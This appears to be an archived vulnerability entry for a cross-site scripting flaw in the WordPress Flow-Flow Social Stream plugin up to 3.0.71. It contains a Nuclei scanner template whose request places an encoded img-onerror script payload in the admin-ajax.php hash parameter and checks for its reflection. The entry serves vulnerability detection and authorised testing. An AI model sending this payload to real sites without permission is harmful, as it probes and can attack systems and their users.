---
title: 'flow-flow-social-stream-xss: WordPress Flow-Flow Social Stream <=3.0.71 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: Flow Flow Social Stream
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/flow-flow-social-stream-xss.yaml
biupoc_url: https://poc.biu.life/ti/aVWAQ3Hp2wmYOhrdn3HYafaqwyDtbikzEInE73w7TfeccyIGx19RasOj9m8sTQppJ2mCjYlt7QbZomC9PWJ-F6Gp9EaGN5dpqGPlhrh64RxcRVbCZ9QQroHWJ_zCeI9_j6mMlEFfP8dt
references:
- https://wpscan.com/vulnerability/8354b34e-40f4-4b70-bb09-38e2cf572ce9/
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-flow-flow-social-stream-unspecified-vulnerability-3-0-71/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/flow-flow-social-streams
- https://www.scribd.com/document/750003702/nykaa
- https://www.ddosi.org/one-fox-v5/
---

# flow-flow-social-stream-xss: WordPress Flow-Flow Social Stream <=3.0.71 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/aVWAQ3Hp2wmYOhrdn3HYafaqwyDtbikzEInE73w7TfeccyIGx19RasOj9m8sTQppJ2mCjYlt7QbZomC9PWJ-F6Gp9EaGN5dpqGPlhrh64RxcRVbCZ9QQroHWJ_zCeI9_j6mMlEFfP8dt) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Flow Flow Social Stream
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Flow-Flow Social Stream 3.0.7.1 and prior is vulnerable to cross-site scripting.

## PoC

```yaml
id: flow-flow-social-stream-xss

info:
  name: WordPress Flow-Flow Social Stream <=3.0.71 - Cross-Site Scripting
  author: alph4byt3
  severity: medium
  description: WordPress Flow-Flow Social Stream 3.0.7.1 and prior is vulnerable to cross-site scripting.
  reference:
    - https://wpscan.com/vulnerability/8354b34e-40f4-4b70-bb09-38e2cf572ce9
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 5.4
    cwe-id: CWE-79,CWE-83
  metadata:
    max-request: 1
  tags: xss,wordpress,wpscan,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/wp-admin/admin-ajax.php?action=fetch_posts&stream-id=1&hash=%3Cimg%20src=x%20onerror=alert(document.domain)%3E'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"hash":"<img src=x onerror=alert(document.domain)>"'
          - '"errors"'
        condition: and

      - type: word
        part: header
        words:
          - 'text/html'

      - type: status
        status:
          - 200
# digest: 490a00463044022025ddc4a3aafea79f44ed7447fff113f5af27da83fd6c8124666f56f0bc7cec22022051d29e4bce4f71bcf3f431a57b31d95fc900ed1f7db2d02e61d875c7282cdd09:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_flow-flow-social-stream-xss-wordpress-flow-flow-social-stream-3-0-71-cross-site-scripting.yaml`](../../pocs/2025/2025_flow-flow-social-stream-xss-wordpress-flow-flow-social-stream-3-0-71-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/flow-flow-social-stream-xss.yaml
- https://wpscan.com/vulnerability/8354b34e-40f4-4b70-bb09-38e2cf572ce9/
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-flow-flow-social-stream-unspecified-vulnerability-3-0-71/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/flow-flow-social-streams
- https://www.scribd.com/document/750003702/nykaa
- https://www.ddosi.org/one-fox-v5/
